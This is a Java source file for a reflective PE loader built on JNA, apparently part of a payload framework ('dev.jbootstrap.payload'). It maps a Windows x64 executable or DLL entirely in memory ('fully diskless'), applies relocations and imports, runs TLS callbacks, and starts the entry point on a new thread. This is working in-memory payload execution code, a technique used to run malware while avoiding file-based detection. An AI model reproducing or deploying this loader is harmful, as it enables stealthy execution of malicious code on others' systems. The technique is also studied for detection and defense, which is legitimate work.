package dev.jbootstrap.payload.mem;

import java.util.Locale;
import java.util.concurrent.TimeUnit;

import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.BaseTSD.SIZE_T;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HMODULE;
import com.sun.jna.platform.win32.WinNT;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.win32.StdCallLibrary;
import com.sun.jna.win32.W32APIOptions;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Reflective PE loader — <b>fully diskless</b>.
 * Maps PE in the current process via {@code VirtualAlloc} / pointer writes only
 * (JVM native memory). No temp files, no {@code WriteFile}.
 */
public final class ReflectivePeLoader {

    private static final String LOG = "pe-reflect";

    private static final int MEM_COMMIT = 0x1000;
    private static final int MEM_RESERVE = 0x2000;
    private static final int PAGE_READWRITE = 0x04;
    private static final int PAGE_READONLY = 0x02;
    private static final int PAGE_EXECUTE = 0x10;
    private static final int PAGE_EXECUTE_READ = 0x20;
    private static final int PAGE_EXECUTE_READWRITE = 0x40;
    private static final int PAGE_WRITECOPY = 0x08;

    private static final int IMAGE_SCN_MEM_EXECUTE = 0x20000000;
    private static final int IMAGE_SCN_MEM_READ = 0x40000000;
    private static final int IMAGE_SCN_MEM_WRITE = 0x80000000;

    private static final int IMAGE_REL_BASED_HIGHLOW = 3;
    private static final int IMAGE_REL_BASED_DIR64 = 10;

    private static final int DLL_PROCESS_ATTACH = 1;

    private ReflectivePeLoader() {}

    public record Result(boolean ok, Integer tid, long base, String message) {}

    /** Local VirtualAlloc / CreateThread / VirtualProtect (current process). */
    private interface Kernel32Local extends StdCallLibrary {
        Kernel32Local INSTANCE = Native.load("kernel32", Kernel32Local.class, W32APIOptions.DEFAULT_OPTIONS);

        Pointer VirtualAlloc(Pointer lpAddress, SIZE_T dwSize, int flAllocationType, int flProtect);

        HANDLE CreateThread(
                Pointer lpThreadAttributes,
                SIZE_T dwStackSize,
                Pointer lpStartAddress,
                Pointer lpParameter,
                DWORD dwCreationFlags,
                IntByReference lpThreadId);

        boolean VirtualProtect(Pointer lpAddress, SIZE_T dwSize, int flNewProtect, IntByReference lpflOldProtect);

        int WaitForSingleObject(HANDLE hHandle, int dwMilliseconds);

        boolean GetExitCodeThread(HANDLE hThread, IntByReference lpExitCode);

        boolean CloseHandle(HANDLE hObject);

        int GetLastError();
    }

    /**
     * Map PE into the current process and start its entry point on a new thread.
     *
     * @param wait if true, wait up to 120s for the entry thread to exit
     */
    public static Result loadAndExecute(byte[] peBytes, String displayName, boolean wait) {
        String label = displayName == null || displayName.isBlank() ? "pe.exe" : displayName;
        String os = System.getProperty("os.name", "").toLowerCase(Locale.ROOT);
        if (!os.contains("windows")) {
            return fail("reflective PE is Windows-only");
        }
        if (!WinProcessMemory.isHost64()) {
            return fail("64-bit JVM required");
        }
        if (peBytes == null || peBytes.length == 0) {
            return fail("empty payload");
        }

        Pointer base = null;
        try {
            PeImage pe = PeImage.parse(peBytes, true);
            if (!pe.isAmd64() || !pe.pe32Plus) {
                return fail("only PE32+ x64 supported (machine=0x" + Integer.toHexString(pe.machine)
                        + " magic=" + (pe.pe32Plus ? "PE32+" : "PE32") + ")");
            }

            DevLog.info(LOG, "parse OK file=" + label
                    + " size=" + peBytes.length
                    + " SizeOfImage=" + pe.sizeOfImage
                    + " ImageBase=0x" + Long.toHexString(pe.imageBase)
                    + " EP=0x" + Integer.toHexString(pe.entryPointRva)
                    + " sections=" + pe.sections.size()
                    + " dll=" + pe.isDll()
                    + " gui=" + pe.isGui()
                    + " relocDir=0x" + Integer.toHexString(pe.relocDirRva)
                    + " importDir=0x" + Integer.toHexString(pe.importDirRva)
                    + " tlsDir=0x" + Integer.toHexString(pe.tlsDirRva));

            // 1) Allocate RW (not RWX yet)
            boolean needReloc;
            try {
                base = virtualAlloc(pe.imageBase, pe.sizeOfImage, PAGE_READWRITE);
                needReloc = false;
                DevLog.info(LOG, "VirtualAlloc preferred OK base=0x"
                        + Long.toHexString(Pointer.nativeValue(base)));
            } catch (PeLoadException preferredFail) {
                DevLog.info(LOG, "preferred ImageBase busy (" + preferredFail.getMessage()
                        + ") — allocating anywhere");
                base = virtualAlloc(0, pe.sizeOfImage, PAGE_READWRITE);
                needReloc = true;
                DevLog.info(LOG, "VirtualAlloc alternate OK base=0x"
                        + Long.toHexString(Pointer.nativeValue(base)));
            }

            long baseAddr = Pointer.nativeValue(base);

            // 2) Headers
            int hdr = Math.min(pe.sizeOfHeaders, peBytes.length);
            base.write(0, peBytes, 0, hdr);
            DevLog.info(LOG, "headers copied " + hdr + " bytes");

            // 3) Sections
            for (PeImage.Section sec : pe.sections) {
                if (sec.rawDataOffset() <= 0 || sec.rawDataSize() <= 0) {
                    DevLog.info(LOG, "section " + sec.name() + " skip (no raw data) VA=0x"
                            + Integer.toHexString(sec.virtualAddress()));
                    continue;
                }
                int copy = Math.min(
                        sec.rawDataSize(),
                        sec.virtualSize() > 0 ? sec.virtualSize() : sec.rawDataSize());
                if (sec.rawDataOffset() + copy > peBytes.length) {
                    copy = Math.max(0, peBytes.length - sec.rawDataOffset());
                }
                if (copy <= 0) {
                    continue;
                }
                int va = sec.virtualAddress();
                if (va < 0 || (long) va + copy > pe.sizeOfImage) {
                    return fail("section " + sec.name() + " VA out of image: 0x"
                            + Integer.toHexString(va) + " +" + copy);
                }
                base.share(va).write(0, peBytes, sec.rawDataOffset(), copy);
                DevLog.info(LOG, "section " + sec.name()
                        + " VA=0x" + Integer.toHexString(va)
                        + " raw=" + copy
                        + " vsize=" + sec.virtualSize()
                        + " chars=0x" + Integer.toHexString(sec.characteristics()));
            }

            // Patch OptionalHeader.ImageBase to actual base (some code reads it)
            patchOptionalImageBase(base, pe, baseAddr);

            // 4) Relocations
            if (needReloc || baseAddr != pe.imageBase) {
                long delta = baseAddr - pe.imageBase;
                int n = applyRelocations(base, pe, delta);
                DevLog.info(LOG, "relocations applied count=" + n + " delta=0x" + Long.toHexString(delta));
            } else {
                DevLog.info(LOG, "relocations skipped (loaded at preferred ImageBase)");
            }

            // 5) Imports
            int imports = resolveImports(base, pe);
            DevLog.info(LOG, "imports resolved dlls=" + imports);

            // 6) Section protection
            applySectionProtection(base, pe);

            // 7) TLS callbacks (before EP)
            runTlsCallbacks(base, pe, baseAddr);

            // 8) Entry
            if (pe.entryPointRva <= 0 || pe.entryPointRva >= pe.sizeOfImage) {
                return fail("bad AddressOfEntryPoint RVA=0x" + Integer.toHexString(pe.entryPointRva));
            }
            Pointer entry = base.share(pe.entryPointRva & 0xFFFFFFFFL);
            DevLog.info(LOG, "entry VA=0x" + Long.toHexString(baseAddr + (pe.entryPointRva & 0xFFFFFFFFL))
                    + " (base+0x" + Integer.toHexString(pe.entryPointRva) + ")");

            if (pe.isDll()) {
                return runDllMain(base, entry, label, wait);
            }
            return runExeEntry(entry, baseAddr, label, wait);
        } catch (PeLoadException e) {
            DevLog.error(LOG, "fail: " + e.getMessage());
            return fail(e.getMessage());
        } catch (Throwable t) {
            String msg = t.getClass().getSimpleName() + ": "
                    + (t.getMessage() == null ? "" : t.getMessage());
            DevLog.error(LOG, "fatal: " + msg);
            return fail(msg);
        }
        // Intentionally do not VirtualFree(base) — entry thread / PE still uses it.
    }

    private static Result runExeEntry(Pointer entry, long baseAddr, String label, boolean wait)
            throws PeLoadException {
        IntByReference tidRef = new IntByReference();
        HANDLE thread = Kernel32Local.INSTANCE.CreateThread(
                null,
                new SIZE_T(0),
                entry,
                null,
                new DWORD(0),
                tidRef);
        if (thread == null) {
            int err = Kernel32.INSTANCE.GetLastError();
            throw new PeLoadException("CreateThread failed err=" + err);
        }
        int tid = tidRef.getValue();
        DevLog.info(LOG, "CreateThread OK tid=" + tid + " for " + label);

        if (!wait) {
            Kernel32Local.INSTANCE.CloseHandle(thread);
            return new Result(true, tid, baseAddr,
                    "reflective EXE started tid=" + tid
                            + " base=0x" + Long.toHexString(baseAddr)
                            + " (" + label + ")");
        }

        int waitRc = Kernel32Local.INSTANCE.WaitForSingleObject(thread, (int) TimeUnit.SECONDS.toMillis(120));
        IntByReference exit = new IntByReference();
        Kernel32Local.INSTANCE.GetExitCodeThread(thread, exit);
        Kernel32Local.INSTANCE.CloseHandle(thread);

        if (waitRc == 0x00000102) { // WAIT_TIMEOUT
            DevLog.info(LOG, "entry thread still running after 120s tid=" + tid);
            return new Result(true, tid, baseAddr,
                    "reflective EXE running tid=" + tid + " (" + label + ")");
        }
        DevLog.info(LOG, "entry thread exited code=" + exit.getValue() + " tid=" + tid);
        return new Result(true, tid, baseAddr,
                "reflective EXE exit=" + exit.getValue()
                        + " tid=" + tid + " (" + label + ")");
    }

    private static Result runDllMain(Pointer moduleBase, Pointer entry, String label, boolean wait) {
        DevLog.info(LOG, "DLL → calling DllMain(DLL_PROCESS_ATTACH) for " + label);
        try {
            // BOOL DllMain(HINSTANCE, DWORD, LPVOID)
            Function fn = Function.getFunction(entry);
            Object ret = fn.invoke(Integer.class, new Object[] {
                    moduleBase,
                    DLL_PROCESS_ATTACH,
                    Pointer.NULL
            });
            int code = ret instanceof Number n ? n.intValue() : 0;
            DevLog.info(LOG, "DllMain returned " + code);
            if (code == 0) {
                return fail("DllMain returned FALSE (" + label + ")");
            }
            return new Result(true, null, Pointer.nativeValue(moduleBase),
                    "reflective DLL attached base=0x" + Long.toHexString(Pointer.nativeValue(moduleBase))
                            + " (" + label + ")"
                            + (wait ? "" : " [DllMain done]"));
        } catch (Throwable t) {
            DevLog.error(LOG, "DllMain crash: " + t.getClass().getSimpleName() + ": " + t.getMessage());
            return fail("DllMain failed: " + t.getMessage());
        }
    }

    private static Pointer virtualAlloc(long preferred, int size, int protect) throws PeLoadException {
        Pointer hint = preferred == 0 ? null : Pointer.createConstant(preferred);
        Pointer p = Kernel32Local.INSTANCE.VirtualAlloc(
                hint,
                new SIZE_T(size),
                MEM_COMMIT | MEM_RESERVE,
                protect);
        if (p == null) {
            throw new PeLoadException("VirtualAlloc failed err=" + Kernel32Local.INSTANCE.GetLastError()
                    + " size=" + size
                    + (preferred != 0 ? " preferred=0x" + Long.toHexString(preferred) : ""));
        }
        return p;
    }

    private static void patchOptionalImageBase(Pointer base, PeImage pe, long actualBase) {
        try {
            int peOff = base.getInt(0x3C);
            // OptionalHeader.ImageBase @ PE32+ = e_lfanew + 4 + 20 + 24 = e_lfanew + 48
            int imageBaseOff = peOff + 4 + 20 + 24;
            base.setLong(imageBaseOff, actualBase);
        } catch (Throwable t) {
            DevLog.warn(LOG, "patch ImageBase skipped: " + t.getMessage());
        }
    }

    private static int applyRelocations(Pointer base, PeImage pe, long delta) throws PeLoadException {
        if (delta == 0) {
            return 0;
        }
        if (pe.relocDirRva == 0 || pe.relocDirSize == 0) {
            throw new PeLoadException("ImageBase mismatch but no .reloc directory — cannot relocate");
        }
        int processed = 0;
        int pos = 0;
        int end = pe.relocDirSize;
        Pointer relocBase = base.share(pe.relocDirRva);
        int patches = 0;
        while (pos + 8 <= end) {
            int pageRva = relocBase.getInt(pos);
            int blockSize = relocBase.getInt(pos + 4);
            if (blockSize < 8) {
                DevLog.warn(LOG, "reloc block size < 8 at +" + pos);
                break;
            }
            if (pos + blockSize > end) {
                DevLog.warn(LOG, "reloc block overruns directory at +" + pos);
                break;
            }
            int count = (blockSize - 8) / 2;
            for (int i = 0; i < count; i++) {
                int entry = relocBase.getShort(pos + 8 + i * 2L) & 0xFFFF;
                int type = entry >>> 12;
                int off = entry & 0x0FFF;
                long rva = (pageRva & 0xFFFFFFFFL) + off;
                if (type == 0) {
                    continue;
                }
                if (type == IMAGE_REL_BASED_DIR64) {
                    if (rva + 8 > pe.sizeOfImage) {
                        throw new PeLoadException("DIR64 reloc out of image RVA=0x" + Long.toHexString(rva));
                    }
                    long cur = base.getLong(rva);
                    base.setLong(rva, cur + delta);
                    patches++;
                } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                    if (rva + 4 > pe.sizeOfImage) {
                        throw new PeLoadException("HIGHLOW reloc out of image RVA=0x" + Long.toHexString(rva));
                    }
                    int cur = base.getInt(rva);
                    base.setInt(rva, (int) ((cur & 0xFFFFFFFFL) + delta));
                    patches++;
                } else {
                    DevLog.warn(LOG, "unsupported reloc type=" + type + " RVA=0x" + Long.toHexString(rva));
                }
            }
            pos += blockSize;
            processed++;
        }
        DevLog.info(LOG, "reloc blocks=" + processed + " patches=" + patches);
        return patches;
    }

    private static int resolveImports(Pointer base, PeImage pe) throws PeLoadException {
        if (pe.importDirRva == 0) {
            DevLog.info(LOG, "no import directory");
            return 0;
        }
        int dllCount = 0;
        int desc = 0;
        while (true) {
            long descOff = (pe.importDirRva & 0xFFFFFFFFL) + desc * 20L;
            if (descOff + 20 > pe.sizeOfImage) {
                throw new PeLoadException("import descriptor out of image");
            }
            int originalFirstThunk = base.getInt(descOff);
            int nameRva = base.getInt(descOff + 12);
            int firstThunk = base.getInt(descOff + 16);
            if (nameRva == 0 && firstThunk == 0) {
                break;
            }
            if (nameRva <= 0 || nameRva >= pe.sizeOfImage) {
                throw new PeLoadException("bad import Name RVA=0x" + Integer.toHexString(nameRva));
            }
            String dllName = base.getString(nameRva);
            HMODULE mod = WinProcessMemory.Kernel32Extra.INSTANCE.LoadLibrary(dllName);
            if (mod == null) {
                int err = Kernel32.INSTANCE.GetLastError();
                throw new PeLoadException("LoadLibraryA failed: " + dllName + " err=" + err
                        + (err == 126 ? " (missing dependency / not on PATH)" : ""));
            }
            dllCount++;
            int iltRva = originalFirstThunk != 0 ? originalFirstThunk : firstThunk;
            int iatRva = firstThunk;
            if (iltRva <= 0 || iatRva <= 0) {
                DevLog.warn(LOG, "skip imports for " + dllName + " (no thunks)");
                desc++;
                continue;
            }

            int idx = 0;
            int resolved = 0;
            while (true) {
                long iltOff = (iltRva & 0xFFFFFFFFL) + idx * 8L;
                long iatOff = (iatRva & 0xFFFFFFFFL) + idx * 8L;
                if (iltOff + 8 > pe.sizeOfImage || iatOff + 8 > pe.sizeOfImage) {
                    throw new PeLoadException("thunk out of image in " + dllName);
                }
                long thunkVal = base.getLong(iltOff);
                if (thunkVal == 0) {
                    break;
                }
                Pointer proc;
                String how;
                if ((thunkVal & 0x8000000000000000L) != 0) {
                    int ord = (int) (thunkVal & 0xFFFF);
                    proc = WinProcessMemory.Kernel32Extra.INSTANCE.GetProcAddress(
                            mod, Pointer.createConstant(ord));
                    how = "ord#" + ord;
                } else {
                    int hintNameRva = (int) (thunkVal & 0x7FFFFFFFL);
                    if (hintNameRva + 3 >= pe.sizeOfImage) {
                        throw new PeLoadException("bad IMAGE_IMPORT_BY_NAME RVA in " + dllName);
                    }
                    String fn = base.getString(hintNameRva + 2L);
                    proc = WinProcessMemory.Kernel32Extra.INSTANCE.GetProcAddress(mod, fn);
                    how = fn;
                }
                if (proc == null) {
                    int err = Kernel32.INSTANCE.GetLastError();
                    throw new PeLoadException("GetProcAddress failed: " + dllName + "!" + how + " err=" + err);
                }
                base.setLong(iatOff, Pointer.nativeValue(proc));
                resolved++;
                idx++;
                if (idx > 100_000) {
                    throw new PeLoadException("import runaway in " + dllName);
                }
            }
            DevLog.info(LOG, "import " + dllName + " funcs=" + resolved);
            desc++;
            if (desc > 10_000) {
                throw new PeLoadException("import descriptor runaway");
            }
        }
        return dllCount;
    }

    private static void applySectionProtection(Pointer base, PeImage pe) throws PeLoadException {
        for (PeImage.Section sec : pe.sections) {
            if (sec.virtualAddress() <= 0) {
                continue;
            }
            long size = sec.virtualSize() > 0 ? sec.virtualSize() : sec.rawDataSize();
            if (size <= 0) {
                continue;
            }
            int prot = mapProtection(sec.characteristics());
            IntByReference old = new IntByReference();
            boolean ok = Kernel32Local.INSTANCE.VirtualProtect(
                    base.share(sec.virtualAddress()),
                    new SIZE_T(size),
                    prot,
                    old);
            if (!ok) {
                int err = Kernel32.INSTANCE.GetLastError();
                DevLog.warn(LOG, "VirtualProtect " + sec.name()
                        + " prot=0x" + Integer.toHexString(prot)
                        + " failed err=" + err + " (continuing)");
            } else {
                DevLog.info(LOG, "protect " + sec.name()
                        + " → 0x" + Integer.toHexString(prot)
                        + " size=" + size);
            }
        }
        // Headers → read-only
        IntByReference old = new IntByReference();
        Kernel32Local.INSTANCE.VirtualProtect(base, new SIZE_T(pe.sizeOfHeaders), PAGE_READONLY, old);
    }

    private static int mapProtection(int characteristics) {
        boolean x = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        boolean r = (characteristics & IMAGE_SCN_MEM_READ) != 0;
        boolean w = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;
        if (x && w) {
            return PAGE_EXECUTE_READWRITE;
        }
        if (x && r) {
            return PAGE_EXECUTE_READ;
        }
        if (x) {
            return PAGE_EXECUTE;
        }
        if (r && w) {
            return PAGE_READWRITE;
        }
        if (w) {
            return PAGE_WRITECOPY;
        }
        if (r) {
            return PAGE_READONLY;
        }
        return PAGE_READONLY;
    }

    private static void runTlsCallbacks(Pointer base, PeImage pe, long baseAddr) {
        if (pe.tlsDirRva == 0 || pe.tlsDirSize == 0) {
            return;
        }
        try {
            // IMAGE_TLS_DIRECTORY64.AddressOfCallBacks at +24
            long cbVa = base.getLong((pe.tlsDirRva & 0xFFFFFFFFL) + 24);
            if (cbVa == 0) {
                DevLog.info(LOG, "TLS present but AddressOfCallBacks=0");
                return;
            }
            DevLog.info(LOG, "TLS callbacks VA=0x" + Long.toHexString(cbVa));
            Pointer arr = new Pointer(cbVa);
            for (int i = 0; i < 64; i++) {
                long fn = arr.getLong(i * 8L);
                if (fn == 0) {
                    break;
                }
                DevLog.info(LOG, "TLS callback[" + i + "] VA=0x" + Long.toHexString(fn));
                try {
                    Function.getFunction(new Pointer(fn)).invoke(new Object[] {
                            Pointer.createConstant(baseAddr),
                            DLL_PROCESS_ATTACH,
                            Pointer.NULL
                    });
                } catch (Throwable t) {
                    DevLog.error(LOG, "TLS callback[" + i + "] failed: "
                            + t.getClass().getSimpleName() + ": " + t.getMessage());
                    throw t;
                }
            }
        } catch (Throwable t) {
            DevLog.warn(LOG, "TLS processing error (continuing): " + t.getMessage());
        }
    }

    private static Result fail(String msg) {
        return new Result(false, null, 0, "reflective: " + msg);
    }
}
